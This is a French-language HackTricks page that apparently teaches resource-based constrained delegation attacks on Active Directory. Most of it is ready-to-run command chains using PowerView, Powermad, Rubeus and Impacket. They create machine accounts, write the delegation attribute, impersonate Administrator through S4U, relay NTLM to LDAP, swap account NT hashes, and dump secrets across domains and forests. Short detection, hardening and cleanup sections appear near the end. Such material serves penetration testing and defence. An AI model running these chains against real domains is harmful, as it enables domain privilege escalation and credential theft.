# <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span>Délégation contrainte basée sur les ressources

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basics-of-resource-based-constrained-delegation"></span>Principes de la délégation contrainte basée sur les ressources

La délégation contrainte basée sur les ressources (RBCD) est similaire à la [délégation contrainte](constrained-delegation.md), mais le sens de la relation de confiance est inversé. La délégation contrainte traditionnelle indique les services auxquels un principal peut déléguer ; la RBCD indique sur la **ressource cible** quels principaux peuvent usurper l’identité d’utilisateurs auprès de celle-ci.<sup>[[12]](#references)</sup>

L’attribut _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ de l’objet cible contient un descripteur de sécurité qui identifie les principaux autorisés à agir au nom d’autres identités sur cette ressource.

Autre différence importante : un principal disposant de **droits d’écriture suffisants sur un compte machine** (`GenericAll`, `GenericWrite`, `WriteDacl`, `WriteProperty` et des droits similaires) peut être en mesure de définir _**msDS-AllowedToActOnBehalfOfOtherIdentity**_. La configuration de la délégation contrainte traditionnelle nécessite généralement un accès administratif plus privilégié.<sup>[[1]](#references)</sup>

Plus précisément, la modification des paramètres classiques de délégation contrainte est généralement subordonnée à la possession du droit `SeEnableDelegationPrivilege` sur un contrôleur de domaine, droit généralement réservé aux administrateurs hautement privilégiés. Avec la RBCD, la décision est prise dans le descripteur de sécurité de l’objet cible : un accès en écriture à la propriété pertinente de l’objet ordinateur peut donc suffire, sans ce droit utilisateur.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="new-concepts"></span>Nouveaux concepts

L’indicateur **`TrustedToAuthForDelegation`** dans `userAccountControl` est souvent présenté comme un prérequis à **S4U2Self**, mais c’est une description incomplète.\
Un principal de service doté d’un SPN peut demander S4U2Self sans cet indicateur. Avec `TrustedToAuthForDelegation`, le ticket de service renvoyé est **transférable** ; sans cet indicateur, le ticket n’est généralement **pas transférable**.<sup>[[5]](#references)</sup>

La délégation contrainte traditionnelle rejette un **TGS non transférable** à l’étape S4U2Proxy. La RBCD peut accepter ce ticket S4U2Self lorsque le descripteur de sécurité de la cible autorise le service demandeur.<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="attack-structure"></span>Structure de l’attaque

> Si vous disposez de **privilèges équivalents à des droits d’écriture** sur un **compte ordinateur**, vous pourriez obtenir un accès privilégié à cette machine.

Supposons que l’attaquant dispose déjà de **privilèges équivalents à des droits d’écriture sur l’objet ordinateur de la victime**.

1. L’attaquant **compromet** un compte doté d’un **SPN** ou **en crée un** (« Service A »). Par défaut, un utilisateur de domaine authentifié peut créer jusqu’à 10 objets ordinateur, selon la valeur de **_MachineAccountQuota_** ; un objet ordinateur fournit automatiquement des SPN utilisables.
2. L’attaquant **abuse de son privilège WRITE** sur l’ordinateur victime (ServiceB) pour configurer la **délégation contrainte basée sur les ressources afin d’autoriser ServiceA à usurper l’identité de n’importe quel utilisateur** auprès de cet ordinateur victime (ServiceB).
3. L’attaquant utilise Rubeus pour mener une **attaque S4U complète** (S4U2Self et S4U2Proxy) de Service A vers Service B pour un utilisateur **disposant d’un accès privilégié à Service B**.
   1. S4U2Self (depuis le compte SPN compromis ou créé) : demander un **TGS représentant l’administrateur auprès de Service A** (non transférable).
   2. S4U2Proxy : utiliser ce **TGS non transférable** pour demander un ticket de service représentant **l’administrateur** auprès de **l’hôte victime**.
   3. Le ticket non transférable peut tout de même fonctionner dans ce flux RBCD, car Service A est autorisé dans le descripteur de sécurité de la ressource cible.
4. L’attaquant peut effectuer une **pass-the-ticket** et **usurper l’identité** de l’utilisateur pour obtenir **un accès au ServiceB de la victime**.<sup>[[1]](#references)</sup>

`MachineAccountQuota=0` ferme la voie par défaut de création d’ordinateurs, mais ne supprime ni les droits d’écriture sur l’objet ordinateur cible ni le contrôle d’un compte existant. Un utilisateur ordinaire contrôlé, sans SPN, peut parfois être utilisé comme principal délégant via la [méthode U2U sans SPN](#spn-less-cross-domain--cross-forest-rbcd), y compris au sein d’un même domaine. Cette voie nécessite toujours un droit d’écriture RBCD effectif, le contrôle des identifiants de l’utilisateur délégant, une identité usurpée pouvant être déléguée, un comportement de chiffrement Kerberos compatible et une modification du hachage NT qui perturbe le compte. Considérez ces éléments comme des prérequis distincts : un attribut RBCD vide ou un quota nul ne prouve à lui seul ni la réussite ni l’innocuité.

Un descripteur RBCD existant peut également désigner un **groupe** plutôt que directement l’ordinateur délégant. Si vous contrôlez un compte d’ordinateur doté d’un SPN et pouvez l’ajouter à ce groupe, cette nouvelle appartenance peut fournir la voie de délégation sans modifier l’attribut RBCD de l’ordinateur cible. Avant de conclure que cette voie fonctionne, vérifiez l’ACL effective du groupe pour l’écriture des appartenances (y compris les ACE de refus), les appartenances imbriquées et l’actualisation du jeton, le SID du principal désigné dans le descripteur, les restrictions de délégation du compte usurpé et le SPN du service cible.

Pour vérifier le _**MachineAccountQuota**_ du domaine, vous pouvez utiliser :

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## <span class="translation-source-anchor" id="attack"></span>Attaque

### <span class="translation-source-anchor" id="creating-a-computer-object"></span>Création d’un objet ordinateur

Vous pouvez créer un objet ordinateur dans le domaine avec **[powermad](https://github.com/Kevin-Robertson/Powermad) :**<sup>[[3]](#references)[[4]](#references)</sup>

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### <span class="translation-source-anchor" id="configuring-resource-based-constrained-delegation"></span>Configuration de la délégation contrainte basée sur les ressources

**Avec le module PowerShell Active Directory**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**Avec powerview**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### <span class="translation-source-anchor" id="performing-a-complete-s4u-attack-windowsrubeus"></span>Exécution d’une attaque S4U complète (Windows/Rubeus)

Tout d’abord, nous avons créé le nouvel objet ordinateur avec le mot de passe `123456` ; nous avons donc besoin du hachage de ce mot de passe :<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

Cette commande affiche les hachages RC4 et AES de ce compte.\
L’attaque peut maintenant être réalisée :<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

Vous pouvez générer des tickets supplémentaires pour plusieurs services en une seule demande, à l’aide du paramètre `/altservice` de Rubeus :

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> Les utilisateurs peuvent être marqués comme **« Le compte est sensible et ne peut pas être délégué. »** Si cet indicateur est activé, le compte ne peut pas être usurpé dans le cadre de ce flux de délégation. BloodHound expose cette propriété lors de l’analyse.

### <span class="translation-source-anchor" id="linux-tooling-end-to-end-rbcd-with-impacket-2024"></span>Outils Linux : RBCD de bout en bout avec Impacket (2024 et versions ultérieures)

Si vous travaillez sous Linux, vous pouvez exécuter la chaîne RBCD complète à l’aide des outils officiels d’Impacket :<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

Remarques
- Si la signature LDAP/LDAPS est imposée, utilisez `impacket-rbcd -use-ldaps ...`.
- Privilégiez les clés AES ; de nombreux domaines modernes limitent RC4. Impacket et Rubeus prennent tous deux en charge les flux exclusivement AES.
- Impacket peut réécrire le `sname` (« AnySPN ») pour certains outils, mais récupérez le SPN correct dès que possible (par exemple, CIFS/LDAP/HTTP/HOST/MSSQLSvc).

### <span class="translation-source-anchor" id="reflective-rbcd-for-an-spn-less-kerberos-only-delegator"></span>RBCD réfléchie pour un délégateur Kerberos sans SPN

Un utilisateur compromis avec **`msDS-AllowedToDelegateTo` mais sans SPN ni `TrustedToAuthForDelegation`** ne peut pas produire le ticket justificatif transférable nécessaire à [la délégation contrainte Kerberos uniquement](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation) avec S4U2Self classique.<sup>[[1]](#references)[[18]](#references)</sup> Si cet utilisateur peut écrire l’attribut RBCD sur son **propre** objet AD, un compte contrôlé par l’attaquant et doté d’un SPN peut d’abord déléguer *à l’utilisateur* .<sup>[[1]](#references)[[18]](#references)</sup> Ce saut RBCD fournit un ticket transférable pour l’utilisateur usurpé vers le compte sans SPN, qui sert alors de justificatif pour un second S4U2Proxy vers un SPN figurant sur la liste d’autorisation de délégation classique du compte compromis.<sup>[[18]](#references)[[19]](#references)</sup>

Pour le premier saut sans SPN, la requête S4U2Proxy du compte auxiliaire doit utiliser **U2U** : `enc-tkt-in-skey` oblige le KDC à chiffrer le ticket avec la clé de session TGT du délégateur plutôt qu’à rechercher une clé SPN.<sup>[[18]](#references)[[19]](#references)</sup> Le KDC a également besoin du bit RBCD dans `PA-PAC-OPTIONS`, du TGT du délégateur et du ticket justificatif S4U2Self.<sup>[[18]](#references)[[20]](#references)</sup> La version dérivée de getST.py d’Impacket de l’auteur ajoute `getST.py` les options `-nospn` et `-tgt` pour cette requête ; la prise en charge de `-nospn`/`-tgt` figure dans la PR #2324 d’Impacket en amont, utilisez donc la version dérivée liée plutôt que de supposer que la version standard de `getST.py` prend en charge cette étape.<sup>[[18]](#references)[[20]](#references)</sup>

Cet exemple suppose que `svc_web` est compromis, peut modifier son propre attribut RBCD et est autorisé à déléguer à `host/dc01.corp.local`. Il suppose également qu’il est possible de créer un compte auxiliaire doté d’un SPN, que RC4 est autorisé et que l’`Administrator` choisi est délégable. Demandez un **TGT RC4** avec le hachage NT du compte compromis. Exécutez le **premier** `getST.py` de la version dérivée de l’auteur ; examinez la sortie de `describeTicket.py` et remplacez ci-dessous la **clé de session TGT RC4** par la valeur correspondante. Le dernier `getST.py` peut être la version standard d’Impacket. Effectuez la demande de TGT **avant** de modifier le hachage NT ; cette modification perturbe le compte de service jusqu’à la réinitialisation de son mot de passe.<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

Contrairement à la [voie RBCD sans SPN ci-dessous](#spn-less-cross-domain--cross-forest-rbcd), cette chaîne utilise le compte sans SPN comme **cible RBCD, puis comme délégateur KCD classique**. Il faut toujours un autre compte contrôlé doté d’un SPN. Si `MachineAccountQuota=0`, un compte SPN déjà contrôlé peut remplacer le nouvel ordinateur ; un quota nul à lui seul n’empêche pas cette voie.<sup>[[18]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="cross-domain--cross-forest-rbcd"></span>RBCD entre domaines et entre forêts

Si le **principal délégant** que vous contrôlez se trouve dans un **domaine différent** (voire une **forêt différente**) de celui de l’**ordinateur ressource**, l’abus relève toujours de la **RBCD**, mais le flux de tickets ne suit plus le schéma habituel `S4U2Self -> S4U2Proxy` à domaine unique.

### <span class="translation-source-anchor" id="cross-domain-rbcd-configure-the-foreign-principal-by-sid"></span>RBCD entre domaines : configurer le principal étranger par son SID

Lorsque vous définissez `msDS-AllowedToActOnBehalfOfOtherIdentity` depuis un **domaine différent**, il se peut que la machine ou l’utilisateur étranger **ne soit pas résolvable par son nom** dans LDAP du domaine cible. Dans ce cas, configurez l’entrée de délégation à l’aide du **SID** du principal étranger plutôt que de son sAMAccountName/UPN.

Cela est particulièrement pertinent lors du relais de NTLM vers LDAP avec `ntlmrelayx.py` :<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid` indique à `ntlmrelayx.py` de traiter `--escalate-user` comme un SID, ce qui est nécessaire lorsque le compte délégant est étranger au domaine cible.
- Même si l’outil affiche `User not found in LDAP`, l’écriture de la délégation peut tout de même réussir, car le descripteur de sécurité stocke directement le SID étranger.

### <span class="translation-source-anchor" id="cross-domain-rbcd-cross-realm-s4u-sequence"></span>RBCD interdomaines : séquence S4U entre royaumes

Une fois le principal étranger ajouté à `msDS-AllowedToActOnBehalfOfOtherIdentity`, le flux interdomaines qui fonctionne est le suivant :<sup>[[9]](#references)[[13]](#references)</sup>

1. Obtenir un **TGT** pour le principal délégant depuis son propre domaine.
2. Demander un **TGT de référence** pour `krbtgt/<target-domain>`.
3. Demander une **référence S4U2Self inter-royaumes** pour l’utilisateur usurpé auprès du contrôleur de domaine cible.
4. Demander le ticket **S4U2Self** proprement dit pour cet utilisateur, de retour dans le domaine délégant.
5. Effectuer **S4U2Proxy** dans le domaine délégant pour obtenir un ticket de référence vers le domaine cible.
6. Effectuer le **S4U2Proxy** final auprès du contrôleur de domaine cible afin d’obtenir le ticket de service pour `cifs/host.target`, `host/host.target`, etc.

C’est pourquoi les outils Linux standard échouent souvent avec le RBCD interdomaines :<sup>[[9]](#references)</sup>
- le **royaume** de la requête peut devoir différer du royaume du TGT utilisé dans le `TGS-REQ`
- la chaîne nécessite des **étapes S4U2Proxy indépendantes**, et pas seulement `S4U2Self` ou `S4U2Self` suivi immédiatement d’un unique `S4U2Proxy`

### <span class="translation-source-anchor" id="cross-domain-rbcd-from-linux"></span>RBCD interdomaines depuis Linux

Synacktiv a publié une implémentation d’Impacket `getST.py` qui reproduit depuis Linux la séquence inter-royaumes en gérant explicitement les deux KDC :<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

En pratique, les nouveaux arguments sont :
- `-dc-ip` : contrôleur de domaine du domaine **délégant**
- `-targetdomain` : domaine de l’**ordinateur ressource**
- `-targetdc` : contrôleur de domaine du domaine **de la ressource**

### <span class="translation-source-anchor" id="cross-forest-rbcd-limitations"></span>Limites du RBCD interforêts

Le RBCD interforêts présente une limite importante : **l’utilisateur usurpé doit appartenir à la même forêt que le principal délégant**. Autrement dit, si le compte machine que vous contrôlez se trouve dans `valhalla.local` et que la ressource cible se trouve dans `asgard.local`, vous ne pouvez généralement **pas** usurper l’identité d’utilisateurs quelconques de `asgard.local` auprès de cette ressource via le RBCD.<sup>[[9]](#references)</sup>

L’exploitation reste possible lorsque :
- l’utilisateur de la **forêt délégante** est **administrateur local** (ou dispose d’autres privilèges) sur l’hôte de la ressource dans l’autre forêt
- une relation d’approbation autorise le chemin d’authentification requis et le SID étranger est accepté dans le descripteur de sécurité de l’ordinateur cible

### <span class="translation-source-anchor" id="cross-forest-rbcd-protocol-quirks"></span>Particularités du protocole RBCD interforêts

Le RBCD interforêts ne se résume pas à « interdomaines avec une relation d’approbation ». Le flux observé présente deux particularités que les outils courants ont longtemps ignorées :<sup>[[9]](#references)</sup>

1. Une requête **S4U2Proxy** supplémentaire qui définit **`PA-PAC-OPTIONS=branch-aware`**
2. Un ticket de service final qui peut être renvoyé en **RC4** , même lorsque d’autres types de chiffrement ont été demandés

Le déroulement pratique est le suivant :

1. Obtenir un TGT pour le principal délégant dans la forêt A.
2. Demander **S4U2Self** pour l’utilisateur usurpé dans la forêt A.
3. Demander **S4U2Proxy** dans la forêt A afin d’obtenir un TGT de référence pour la forêt B.
4. Envoyer une deuxième requête **S4U2Proxy** dans la forêt A, **sans** le ticket S4U2Self comme ticket supplémentaire, mais avec `branch-aware` activé, afin d’obtenir un autre TGT de référence pour la forêt B.
5. Demander éventuellement un ticket de service normal dans la forêt B pour le principal délégant (ce ticket n’est pas nécessaire à l’exploitation finale).
6. Utiliser les tickets de référence des étapes 3 et 4 pour demander le ticket final **S4U2Proxy** dans la forêt B, destiné au SPN cible pour l’utilisateur de la forêt A usurpé.

### <span class="translation-source-anchor" id="cross-forest-rbcd-from-linux"></span>RBCD interforêts depuis Linux

La même branche d’Impacket de Synacktiv ajoute une option `-forest` pour cette logique :<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### <span class="translation-source-anchor" id="recursive-multi-domain-rbcd-3-domains"></span>RBCD récursif sur plusieurs domaines (3 domaines ou plus)

Dans les **forêts à plusieurs domaines**, **S4U2Self** et **S4U2Proxy** peuvent tous deux être **récursifs** , au lieu de s’arrêter après une seule référence :

- **S4U2Self récursif** : la première requête `S4U2Self` est envoyée au **domaine de l’utilisateur usurpé**, les étapes intermédiaires entre domaines parents et enfants sont parcourues au moyen de références `TGS-REQ` normales pour `krbtgt/<REALM>`, et le **`S4U2Self` final** est envoyé dans le **domaine propre au principal délégant**.
- Cela signifie que **la simple possession d’un TGT** pour un compte machine peut suffire à usurper un **administrateur d’un autre domaine de la même forêt** et à demander `cifs/host`, `host/host`, `wsman/host`, etc.
- **S4U2Proxy récursif** suit la chaîne d’approbation de la même manière : les étapes intermédiaires réutilisent le ticket précédent comme TGT tout en demandant la référence `krbtgt/<REALM>` suivante, et seule la dernière étape renvoie le ticket de service final.<sup>[[10]](#references)</sup>

Voici un exemple pratique dans une même forêt :

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### <span class="translation-source-anchor" id="spn-less-cross-domain--cross-forest-rbcd"></span>RBCD interdomaines ou interforêts sans SPN

Si le **principal délégant est un utilisateur sans SPN**, la dernière requête récursive `S4U2Self` échoue avec **`KDC_ERR_S_PRINCIPAL_UNKNOWN`**. La solution consiste à **réessayer uniquement la dernière étape avec `S4U2Self+U2U`**.<sup>[[10]](#references)</sup>

Résumé de la chaîne d’abus :

1. Authentifiez-vous avec le **hachage NT** pour inciter le KDC à utiliser **RC4-HMAC (etype 23)**.
2. Demandez d’abord **`-self -u2u`** et conservez ce ticket à part de l’étape de proxy ultérieure.
3. Extrayez la **clé de session du TGT** avec `describeTicket.py`.
4. Remplacez le **hachage NT** de l’utilisateur par cette **clé de session** à l’aide de `changepasswd.py -newhashes <session_key>`.
5. Réutilisez le ticket `S4U2Self+U2U` comme **`-additional-ticket`** lors d’une requête **`-proxy`** distincte.

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

Précautions d’utilisation :

- Lorsque le **premier saut approuvé mène déjà à une autre forêt**, privilégiez l’algorithme **tenant compte des branches** (`getST.py ... -forest`) pour reproduire le comportement natif de Windows. Si la forêt étrangère n’est atteinte que **plus tard** dans la chaîne, le flux récursif qui ne tient pas compte des branches peut néanmoins fonctionner.<sup>[[9]](#references)</sup>
- Sur les contrôleurs de domaine **Windows Server 2022/2025** récents, le forçage de RC4 peut échouer avec **`KDC_ERR_ETYPE_NOSUPP`** en raison de la dépréciation de RC4 ; cela peut rendre **le RBCD sans SPN impossible** , même si le RBCD classique basé sur un SPN fonctionne toujours avec AES.<sup>[[15]](#references)</sup>
- Exécutez **`S4U2Self+U2U` avant de modifier le hachage ou le mot de passe de l’utilisateur** : `SamrChangePasswordUser` ne recalcule **pas** les clés AES Kerberos du compte ; modifier d’abord le mot de passe peut donc compromettre les demandes de tickets ultérieures.<sup>[[14]](#references)</sup>
- Le compte usurpé doit toujours être **délégable** : les **utilisateurs protégés** et les comptes ayant l’attribut **`NOT_DELEGATED`** / l’option **« Le compte est sensible et ne peut pas être délégué »** bloquent la chaîne.

## <span class="translation-source-anchor" id="detection--hardening-notes"></span>Notes sur la détection et le renforcement de la sécurité

- Les chemins RBCD entre domaines et forêts sont encore généralement créés par **abus des ACL** ou par **relais vers LDAP**. Activez la **signature LDAP** et la **liaison de canal LDAP** sur les contrôleurs de domaine pour bloquer les méthodes de configuration courantes.
- Vérifiez qui peut modifier `msDS-AllowedToActOnBehalfOfOtherIdentity` sur les objets ordinateur et résolvez les SID enregistrés, y compris ceux des **principaux de sécurité étrangers**.
- Dans les environnements où les relations d’approbation sont nombreuses, examinez l’**authentification sélective**, le **filtrage des SID** et vérifiez si des utilisateurs d’une forêt étrangère disposent de droits d’**administrateur local** sur les hôtes de ressources.

### <span class="translation-source-anchor" id="accessing"></span>Accès

La dernière ligne de commande effectuera l’**attaque S4U complète et injectera le TGS** d’Administrator sur l’hôte victime, en **mémoire**.\
Dans cet exemple, un TGS a été demandé pour le service **CIFS** au nom d’Administrator ; vous pourrez donc accéder à **C$** :

```bash
ls \\victim.domain.local\C$
```

### <span class="translation-source-anchor" id="abuse-different-service-tickets"></span>Abuser de différents tickets de service

Découvrez les [**tickets de service disponibles ici**](silver-ticket.md#available-services).

## <span class="translation-source-anchor" id="enumerating-auditing-and-cleanup"></span>Énumération, audit et nettoyage

### <span class="translation-source-anchor" id="enumerate-computers-with-rbcd-configured"></span>Énumérer les ordinateurs configurés avec RBCD

PowerShell (décodage du SD pour résoudre les SID) :

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket (lecture ou vidage en une seule commande) :

```bash
# Read who can delegate to VICTIM
impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### <span class="translation-source-anchor" id="cleanup--reset-rbcd"></span>Nettoyage / réinitialisation de RBCD

- PowerShell (effacer l’attribut) :

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## <span class="translation-source-anchor" id="kerberos-errors"></span>Erreurs Kerberos

- **`KDC_ERR_ETYPE_NOTSUPP`** : cela signifie que Kerberos est configuré pour ne pas utiliser DES ni RC4 et que vous ne fournissez que le hachage RC4. Fournissez à Rubeus au moins le hachage AES256 (ou fournissez-lui simplement les hachages RC4, AES128 et AES256). Exemple : `[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** pendant `-self` pour un utilisateur normal : le principal délégant n’a probablement **aucun SPN**. Réessayez le **dernier saut** avec **`S4U2Self+U2U`** au lieu d’un `S4U2Self` classique.<sup>[[10]](#references)</sup>
- **`KDC_ERR_ETYPE_NOSUPP`** pendant une **RBCD sans SPN** : les contrôleurs de domaine récents peuvent rejeter la méthode **RC4-HMAC** forcée, requise par l’astuce `S4U2Self+U2U` + substitution de clé de session. Essayez plutôt une méthode RBCD classique **avec SPN** et AES.<sup>[[10]](#references)[[15]](#references)</sup>
- **`KRB_AP_ERR_SKEW`** : cela signifie que l’heure de l’ordinateur actuel diffère de celle du contrôleur de domaine et que Kerberos ne fonctionne pas correctement.
- **`preauth_failed`** : cela signifie que le nom d’utilisateur et les hachages fournis ne permettent pas de se connecter. Vous avez peut-être oublié d’ajouter le caractère « $ » au nom d’utilisateur lors de la génération des hachages (`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`)
- **`KDC_ERR_BADOPTION`** pendant S4U2Proxy : vérifiez les restrictions de délégation du compte usurpé, l’indicateur « forwardable » du ticket de preuve et si KCD classique ou le descripteur RBCD de la cible autorise ce saut. Il s’agit d’une **erreur de stratégie de délégation du KDC**, et non d’un test visant à déterminer si le service cible est actif ou si l’utilisateur dispose d’un accès au niveau applicatif. Un SPN cible non enregistré produit normalement plutôt **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** .<sup>[[21]](#references)[[22]](#references)</sup>

## <span class="translation-source-anchor" id="notes-relays-and-alternatives"></span>Remarques, relais et solutions de remplacement

- Vous pouvez également écrire le SD RBCD via les services Web Active Directory (ADWS) si LDAP est filtré. Voir :


{{#ref}}
adws-enumeration.md
{{#endref}}

- Les chaînes de relais Kerberos aboutissent souvent à RBCD pour obtenir SYSTEM local en une seule étape. Voir des exemples pratiques de bout en bout :


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- Si la signature LDAP et la liaison de canal sont **désactivées** et que vous pouvez créer un compte machine, des outils comme **KrbRelayUp** peuvent relayer vers LDAP une authentification Kerberos forcée, définir `msDS-AllowedToActOnBehalfOfOtherIdentity` pour votre compte machine sur l’objet ordinateur cible, et usurper immédiatement l’identité d’**Administrator** via S4U depuis une machine distante.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Références

